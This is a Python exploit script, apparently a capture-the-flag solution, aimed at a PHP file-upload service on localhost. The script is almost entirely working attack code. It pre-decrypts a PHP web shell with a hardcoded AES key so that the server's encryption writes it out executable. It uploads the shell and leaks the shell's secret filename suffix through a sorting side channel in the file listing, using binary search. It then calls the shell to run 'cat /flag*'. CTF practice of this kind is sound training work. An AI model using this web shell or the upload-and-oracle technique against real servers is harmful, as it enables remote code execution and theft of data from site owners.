#!/usr/bin/env python3
from bs4 import BeautifulSoup
from tqdm import tqdm
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
import requests

HOST = "http://localhost:8000"
SHELL = "shell.php"
SUFFIX_LENGTH = 16
ALPHABET = "0123456789abcdef"
COMMAND = "cat /flag*"
KEY = b'Th1s1s_3NcRYpT1On-At_R3St-r1GhT?'


def upload(filename, content=""):
    files = {'file': (filename, content)}
    r = requests.post(HOST + "/upload.php", files=files)
    if "upload.php" in r.url:
        raise Exception(r.text)


def get_files():
    r = requests.get(HOST + "/index.php")
    soup = BeautifulSoup(r.text, 'html.parser')
    files = []
    for link in soup.find_all('a'):
        href = link.get('href')
        if href and 'view.php' in href:
            name = link.text
            files.append(name)
    return files


def remove(file_id):
    r = requests.get(HOST + f"/delete.php?id={file_id}")
    if "index.php" not in r.url:
        raise Exception(r.text)


def test(prefix):
    # high character after prefix to ensure consistent sorting
    name = f"shell_{prefix}~.test"
    upload(name)
    files = get_files()
    return files.index(SHELL) < files.index(name)


def binary_search():
    prefix = ""
    pbar = tqdm(range(SUFFIX_LENGTH))
    for _ in pbar:
        low = 0
        high = len(ALPHABET) - 1
        while low < high:
            mid = (low + high) // 2
            test_prefix = prefix + ALPHABET[mid]
            if test(test_prefix):
                high = mid
            else:
                low = mid + 1
        prefix += ALPHABET[low]
        pbar.set_description(prefix)
    return prefix


if __name__ == "__main__":
    while True:
        try:
            remove(0)
        except Exception:
            break

    php = b"<?php system($_GET['cmd']); die() ?>"
    cipher = AES.new(KEY, AES.MODE_ECB)
    # Decrypt once so that it encrypts it to the text we want
    data = cipher.decrypt(pad(php, AES.block_size))

    upload(SHELL, data)
    print("Files:", get_files())

    secret_suffix = binary_search()
    print(f"FOUND SUFFIX: {secret_suffix}")

    filename, ext = SHELL.split('.', 1)
    r = requests.get(HOST + f"/uploads/{filename}_{secret_suffix}.{ext}",
                     params={'cmd': COMMAND})
    print(r.text)
